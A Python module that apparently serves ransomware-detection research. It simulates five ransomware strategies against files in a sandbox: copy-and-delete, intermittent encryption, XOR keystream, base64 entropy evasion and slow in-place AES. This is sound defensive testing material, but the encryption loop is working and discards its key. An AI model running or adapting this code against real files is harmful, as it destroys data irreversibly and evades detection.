"""Additional, structurally different ransomware-behaviour simulators (sandbox only).

Written separately from ransomware_sim.py and NEVER used for training - only for testing
generalisation. Each mimics a documented real-world ransomware strategy:

  copydelete : read original, write encrypted COPY under a new random name, delete original
               (typical of many families; no in-place overwrite)
  partial    : encrypt only the first 25% of each file ("intermittent encryption", used by
               LockFile/BlackCat/etc. to evade speed-based detection)
  xorstream  : different cipher implementation (hash-based keystream XOR), random extension
  b64evasive : evasion attempt - ciphertext is base64-encoded so entropy is ~6 bits/byte, not 8
  lowslow    : AES in place but only 1 file every ~0.7 s (low-and-slow evasion)
"""
import argparse
import base64
import hashlib
import os
import random
import string
import time

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

from .sandbox import assert_sandbox, list_files


def _aes(data, key):
    n = os.urandom(16)
    e = Cipher(algorithms.AES(key), modes.CTR(n)).encryptor()
    return n + e.update(data) + e.finalize()


def _xor_stream(data, key):
    out, ctr = bytearray(), 0
    while len(out) < len(data):
        out += hashlib.sha256(key + ctr.to_bytes(8, "little")).digest()
        ctr += 1
    return bytes(a ^ b for a, b in zip(data, out))


def run(sandbox, mode, delay):
    assert_sandbox(sandbox)
    key = os.urandom(32)
    files = [f for f in list_files(sandbox) if not f.endswith(".zip")]
    random.shuffle(files)
    ext = "." + "".join(random.choices(string.ascii_lowercase, k=5))
    for p in files:
        try:
            data = open(p, "rb").read()
            if mode == "copydelete":
                d = os.path.dirname(p)
                with open(os.path.join(d, "".join(random.choices(string.hexdigits, k=12)) + ext), "wb") as f:
                    f.write(_aes(data, key))
                os.remove(p)
            elif mode == "partial":
                cut = max(1, len(data) // 4)
                with open(p, "wb") as f:
                    f.write(_aes(data[:cut], key) + data[cut:])
            elif mode == "xorstream":
                with open(p, "wb") as f:
                    f.write(_xor_stream(data, key))
                os.replace(p, p + ext)
            elif mode == "b64evasive":
                with open(p, "wb") as f:
                    f.write(base64.b64encode(_aes(data, key)))
            elif mode == "lowslow":
                with open(p, "wb") as f:
                    f.write(_aes(data, key))
        except OSError:
            continue
        time.sleep(random.uniform(*delay))


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("sandbox")
    ap.add_argument("--mode", required=True, choices=["copydelete", "partial", "xorstream", "b64evasive", "lowslow"])
    ap.add_argument("--speed", default="medium", choices=["fast", "medium", "slow"])
    a = ap.parse_args()
    d = {"fast": (0, 0.01), "medium": (0.03, 0.08), "slow": (0.15, 0.3)}[a.speed]
    if a.mode == "lowslow":
        d = (0.6, 0.8)
    run(a.sandbox, a.mode, d)
